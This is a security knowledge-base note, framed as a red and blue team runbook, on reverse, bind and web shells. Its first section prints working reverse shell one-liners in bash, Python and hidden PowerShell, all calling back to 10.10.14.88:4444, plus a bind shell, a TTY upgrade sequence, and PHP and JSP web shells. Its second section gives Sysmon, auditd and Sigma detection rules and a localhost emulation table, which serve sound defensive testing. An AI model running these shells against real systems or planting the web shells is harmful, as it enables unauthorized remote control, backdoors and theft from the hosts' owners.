---
title: "Interactive Shell Paradigms: Reverse, Bind, and Web Shells"
aliases:
  - "Types of Shells"
  - "Reverse and Bind Shells"
  - "Web Shells"
  - "TTY Stabilization"
tags:
  - offensive-security/shells
  - red-team/execution
  - blue-team/detection
  - purple-team/validation
  - mitre/t1059.004
  - mitre/t1059.001
  - mitre/t1071.001
color: "#ffb800"
icon: "🐚"
flame: "burning-amber-inferno"
date_created: 2026-09-26
last_modified: 2026-09-27
status: Tactical Operations Dossier
classification: RESTRICTED // RED_TEAM_LEAD // PURPLE_OPS
cvss_score: 9.0
summary: "Dual-lens weaponization and defense runbook covering POSIX and Windows reverse TCP sockets, raw TTY stabilization, bind shells, web shell gateways, Sysmon Event ID 3 network telemetry, and Sigma detection rules."
---

<!-- BREADCRUMB TELEMETRY -->
<div style="font-family: var(--font-monospace); font-size: 11px; color: #4d6980; margin-bottom: 14px; letter-spacing: 0.5px; display: flex; justify-content: space-between; align-items: center; border-bottom: 1px solid rgba(0, 245, 255, 0.15); padding-bottom: 6px;">
  <div>
    [[01 - Offensive Security|01 - Offensive Security]] / <span style="color: #ffb800; font-weight: bold;">Types Of Shells</span>
  </div>
  <div style="display: flex; gap: 10px; font-size: 10px;">
    <span style="color: #ff0055; font-weight: 700;">[RED_TEAM: ATTACK_OPS]</span>
    <span style="color: #00f0ff; font-weight: 700;">[BLUE_TEAM: TELEMETRY_DEFENSE]</span>
    <span style="color: #b026ff; font-weight: 700;">[PURPLE_TEAM: VALIDATION]</span>
  </div>
</div>

<!-- MISSION HUD HEADER -->
<div class="mission-header" style="border-top: 3px solid #ffb800; background: linear-gradient(180deg, rgba(255, 184, 0, 0.08) 0%, rgba(7, 11, 18, 0.95) 100%);">
  <div class="mission-top-strip">
    <span class="mission-id" style="color: #ffb800;">[OPERATIONAL_RUNBOOK // DUAL_LENS_SPEC v6.0]</span>
    <span class="mission-clearance" style="color: #00ff66; border-color: rgba(0, 255, 102, 0.4);">CLEARANCE: RED_TEAM_LEAD // PURPLE_ANALYST</span>
  </div>
  <h1 class="mission-title"><span class="accent-cyan" style="color: #ffb800;">SHELL PARADIGMS</span> // <span class="accent-crimson" style="color: #ff0055;">EXECUTION &amp; TELEMETRY</span></h1>
  <div style="color: #8faec5; font-size: 13px; line-height: 1.6;">
    Dual-lens technical blueprint analyzing interactive command channels across hostile operating environments. Red team workflows weaponize non-interactive pipes into fully stabilized POSIX pseudo-terminals (PTY) and living-off-the-land PowerShell network sockets. Blue and purple team workflows monitor anomalous network socket binding, unparented command interpreters, and Sysmon network connection forensics.
  </div>
  
  <div class="mission-metrics-row" style="margin-top: 14px;">
    <div class="mission-metric">DEFAULT VECTOR: <strong style="color: #ff0055;">REVERSE TCP SOCKET</strong></div>
    <div class="mission-metric">FALLBACK VECTOR: <strong style="color: #ffb800;">HTTP WEB SHELL GATEWAY</strong></div>
    <div class="mission-metric">DEFENSE BARRIER: <strong style="color: #00f0ff;">SYSMON EID 3 / KERNEL PTY AUDIT</strong></div>
  </div>
</div>

<!-- DUAL TELEMETRY SPLIT BADGE -->
<div style="display: grid; grid-template-columns: 1fr 1fr; gap: 14px; margin: 18px 0; font-family: var(--font-monospace);">
  <div style="background: rgba(255, 0, 85, 0.06); border: 1px solid rgba(255, 0, 85, 0.35); border-radius: 6px; padding: 12px 16px;">
    <div style="color: #ff0055; font-size: 11px; font-weight: 800; letter-spacing: 1px; margin-bottom: 4px;">🔴 SECTION 01 // RED TEAM OPERATIONS</div>
    <div style="font-size: 11px; color: #8faec5;">Raw TCP socket one-liners, PowerShell TCPClient streams, PTY terminal upgrade sequences, and bind shell stagers.</div>
  </div>
  <div style="background: rgba(0, 245, 255, 0.06); border: 1px solid rgba(0, 245, 255, 0.35); border-radius: 6px; padding: 12px 16px;">
    <div style="color: #00f0ff; font-size: 11px; font-weight: 800; letter-spacing: 1px; margin-bottom: 4px;">🔵 SECTION 02 // BLUE &amp; PURPLE TEAM DEFENSE</div>
    <div style="font-size: 11px; color: #8faec5;">Sysmon Event ID 3 network associations, Linux socket inode audits, Sigma reverse shell rules, and purple team checklists.</div>
  </div>
</div>

<!-- TACTICAL SHELL SELECTION MATRIX (ZERO MERMAID) -->
<div class="decision-matrix" style="margin: 20px 0;">
  <div class="decision-trigger-box">
    <span class="decision-trigger-label">SELECTION CALCULUS</span>
    <span class="decision-trigger-text">Triggered from [[01 - Offensive Security/Initial FootHold|Initial FootHold]] &rarr; Evaluating Target Perimeter &amp; Egress Policy</span>
  </div>
  <div class="decision-branches-grid">
    <div class="decision-branch-card branch-opt-a">
      <div class="branch-condition" style="color: #00ff66;">⚡ OUTBOUND TRAFFIC PERMITTED</div>
      <div class="branch-action">Reverse TCP Socket Ingress</div>
      <div class="branch-subtext">Target connects back to attacker listener on ports 443, 80, or 4444. Bypasses all ingress NAT barriers.</div>
    </div>
    <div class="decision-branch-card branch-opt-b">
      <div class="branch-condition" style="color: #ffd166;">🛡️ STRICT EGRESS FILTERING ACTIVE</div>
      <div class="branch-action">Bind Shell Ingress (High Port)</div>
      <div class="branch-subtext">Target binds listener locally. Operator connects inbound directly. Requires accessible port/NAT route.</div>
    </div>
    <div class="decision-branch-card branch-opt-c">
      <div class="branch-condition" style="color: #ff0055;">🚫 BIDIRECTIONAL PORT BLOCK</div>
      <div class="branch-action">HTTP/HTTPS Web Shell Tunnel</div>
      <div class="branch-subtext">Stateless command injection through pre-staged web application backdoors over existing HTTP service.</div>
    </div>
  </div>
</div>

---

# 🔴 SECTION 01 // RED TEAM OPERATIONS & EXPLOITATION

### Reverse TCP Socket Weaponization & Living-Off-The-Land Cradles

A reverse shell establishes an outbound TCP socket from the compromised target back to the attacker's listening workstation. Outbound connections routinely traverse enterprise firewalls and Network Address Translation (NAT) gateways uninspected.

```
+───────────────────────────+    TCP Socket (Outbound)    +────────────────────────────+
| Compromised Target Host   | ──────────────────────────> | Operator Command Listener  |
| /dev/tcp/10.10.14.88/4444 |                             | nc -lvnp 4444              |
+───────────────────────────+                             +────────────────────────────+
              │                                                         │
              │ Duplicate file descriptors (0, 1, 2)                     │
              └─────────────────────────────────────────────────────────┘
```

> [!code-red] OPERATOR_PAYLOAD // MULTI-ENVIRONMENT REVERSE SOCKET CRADLES
> ```bash
> # Linux Bash Device File Redirection (/dev/tcp)
> bash -c 'bash -i >& /dev/tcp/10.10.14.88/4444 0>&1'
> 
> # Linux POSIX Named Pipe FIFO (Bypasses systems without /dev/tcp support)
> rm -f /tmp/f; mkfifo /tmp/f; cat /tmp/f | /bin/sh -i 2>&1 | nc 10.10.14.88 4444 > /tmp/f
> 
> # Python In-Memory Socket Spawn
> python3 -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("10.10.14.88",4444));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call(["/bin/bash","-i"])'
> ```

On Windows targets where native utilities are restricted, living-off-the-land PowerShell one-liners establish high-throughput interactive streams without dropping binaries to disk:

> [!code-red] OPERATOR_STAGER // WINDOWS POWERSHELL MEMORY-ONLY TCPCLIENT
> ```powershell
> # Memory-only interactive TCPClient stream (Bypasses standard AV disk scans)
> powershell -NoP -NonI -W Hidden -Exec Bypass -Command "$c=New-Object System.Net.Sockets.TCPClient('10.10.14.88',4444);$s=$c.GetStream();[byte[]]$b=0..65535|%{0};while(($i=$s.Read($b,0,$b.Length)) -ne 0){;$d=(New-Object -TypeName System.Text.ASCIIEncoding).GetString($b,0,$i);$o=(iex $d 2>&1 | Out-String );$r=$o+'PS '+(pwd).Path+'> ';$by=([text.encoding]::ASCII).GetBytes($r);$s.Write($by,0,$by.Length);$s.Flush()};$c.Close()"
> ```

---

### Posix Pseudo-Terminal (PTY) Stabilization & Raw TTY Upgrades

Raw Netcat connections capture standard input and output streams but lack terminal handling capabilities (`termios`). Without full terminal stabilization, interactive utilities (`sudo`, `su`, `vi`, `top`) cause the shell to freeze, and pressing `Ctrl+C` kills the entire remote session.

> [!code-red] OPERATOR_PROCEDURE // 3-STEP RAW TTY STABILIZATION SEQUENCE
> ```bash
> # Step 1: In the spawned Netcat session, spawn a pseudo-terminal via Python
> python3 -c 'import pty; pty.spawn("/bin/bash")'
> 
> # Step 2: Background the session using Ctrl + Z
> # In your local attack machine's terminal, disable echoing and pass raw keystrokes
> stty raw -echo; fg
> 
> # Step 3: Reinitialize terminal environment inside the revived shell
> reset
> export TERM=xterm-256color
> export SHELL=/bin/bash
> stty rows 38 columns 140
> ```

---

### Bind Shell Engineering & Egress-Restricted Port Interception

When aggressive egress firewalls prevent outbound traffic to the Internet, operators configure the target to bind an open listener on an allowed local port (e.g., port 8080, 8443, or 21):

> [!code-red] OPERATOR_PAYLOAD // POSIX BIND SHELL LISTENER
> ```bash
> # Target executes: Bind listener on TCP 8443
> rm -f /tmp/b; mkfifo /tmp/b; cat /tmp/b | /bin/bash -i 2>&1 | nc -lvp 8443 > /tmp/b
> 
> # Operator connects inbound from attack box:
> nc -nv 10.129.42.190 8443
> ```

---

### Stateless Web Shell Gateways & In-Memory Command Dispatchers

Web shells provide persistent, stealthy fallback access using legitimate web services (HTTP ports 80 and 443). Commands are evaluated on an ad-hoc basis per request:

> [!code-red] OPERATOR_PAYLOAD // MULTI-RUNTIME WEB SHELL DISPATCHERS
> ```php
> /* PHP Web Shell */
> <?php if(isset($_REQUEST['cmd'])) { echo "<pre>" . shell_exec($_REQUEST['cmd']) . "</pre>"; } ?>
> ```
> ```jsp
> <%-- JSP Tomcat Dispatcher --%>
> <% if (request.getParameter("cmd") != null) {
>     Process p = Runtime.getRuntime().exec(request.getParameter("cmd"));
>     java.io.InputStream in = p.getInputStream();
>     int a = -1; byte[] b = new byte[1024];
>     while((a = in.read(b)) != -1) { out.print(new String(b, 0, a)); }
> } %>
> ```

---

# 🔵 SECTION 02 // BLUE & PURPLE TEAM DEFENSE

### Network Socket & Egress Connection Telemetry (Sysmon Event ID 3)

Command interpreters (`cmd.exe`, `powershell.exe`, `bash`) almost never establish direct outbound network sockets during standard operations. On Windows endpoints, **Sysmon Event ID 3 (NetworkConnect)** provides immediate high-fidelity alerting when an interactive interpreter initiates an external socket:

> [!code-blue] SOC_TELEMETRY // SYSMON NETWORK CONNECTION FILTER (SysmonConfig.xml)
> ```xml
> <Sysmon schemaversion="4.90">
>   <EventFiltering>
>     <RuleGroup name="Reverse Shell Socket Detection" groupRelation="or">
>       <NetworkConnect onmatch="include">
>         <Image condition="end with">cmd.exe</Image>
>         <Image condition="end with">powershell.exe</Image>
>         <Image condition="end with">pwsh.exe</Image>
>         <Image condition="end with">wscript.exe</Image>
>         <Image condition="end with">cscript.exe</Image>
>         <Image condition="end with">rundll32.exe</Image>
>       </NetworkConnect>
>     </RuleGroup>
>   </EventFiltering>
> </Sysmon>
> ```

---

### Linux Process Telemetry: TTY Allocations & Shell Ingress Monitoring

On Linux systems, monitor the allocation of `/dev/pts/*` pseudo-terminals by processes that originate from service accounts (`www-data`, `nobody`):

> [!code-blue] AUDIT_TELEMETRY // LINUX AUDITD PSEUDO-TERMINAL ALLOCATION
> ```bash
> # Track invocation of pty allocation libraries and interpreters by service accounts
> -a always,exit -F arch=b64 -S execve -F path=/usr/bin/python3 -F uid=33 -k pty_spawn_detection
> -a always,exit -F arch=b64 -S execve -F path=/bin/bash -F uid=33 -k service_shell_spawn
> -a always,exit -F arch=b64 -S socket -F a0=2 -k network_socket_creation
> ```

---

### Production Sigma Detection Rule: Interactive Reverse Shell Connections

> [!code-blue] SIGMA_RULE // NETWORK CONNECTION INITIATED BY COMMAND INTERPRETER
> ```yaml
> title: Outbound Network Connection Initiated by Command Interpreter
> id: 8b39d1b0-1284-4e2a-a92c-569201f82e11
> status: production
> description: Detects command shells initiating outbound network connections, characteristic of reverse shell activity
> references:
>     - https://attack.mitre.org/techniques/T1059/001/
>     - https://attack.mitre.org/techniques/T1071/001/
> author: GHOST_NET Cyber Defense Core
> date: 2026-09-27
> logsource:
>     category: network_connection
>     product: windows
> detection:
>     selection:
>         Image|endswith:
>             - '\cmd.exe'
>             - '\powershell.exe'
>             - '\pwsh.exe'
>         Initiated: 'true'
>     filter_local:
>         DestinationIp|startswith:
>             - '127.'
>             - '::1'
>     condition: selection and not filter_local
> fields:
>     - Image
>     - CommandLine
>     - DestinationIp
>     - DestinationPort
> level: high
> ```

---

### Atomic Red Team Purple Emulation Runbook

| Emulation ID | MITRE Technique | Emulation Command (Attack Vector) | Expected Defense Signature |
| :--- | :--- | :--- | :--- |
| **ART-1059-01** | `T1059.001: PowerShell` | `powershell -nop -c "New-Object Net.Sockets.TCPClient('127.0.0.1',4444)"` | Sysmon Event ID 3 (NetworkConnect) |
| **ART-1059-02** | `T1059.004: Bash Socket` | `bash -i >& /dev/tcp/127.0.0.1/4444 0>&1` | Auditd `network_socket_creation` |
| **ART-1071-01** | `T1071.001: Web Shell` | `curl "http://localhost/shell.php?cmd=whoami"` | Access Log query param `?cmd=` |

---

## 🔗 Neural Synapse Connections
* **Operations Board:** [[01 - Offensive Security/Red Team Operations Board|Kill Chain Phase 02: Initial Access & Weaponization]]
* **Upstream Ingress:** [[01 - Offensive Security/Initial FootHold|Initial Foothold (Web Shell Ingress)]]
* **Tool Delivery:** [[01 - Offensive Security/File Transfer|File Transfer & Payload Staging]]
* **Privilege Elevation:** [[01 - Offensive Security/Privilege Escalation|Local Privilege Escalation (UID 0)]]
* **Defensive Forensics:** [[00 - Incident Response/Nexus Incident|Nexus Incident Memory Dump]]
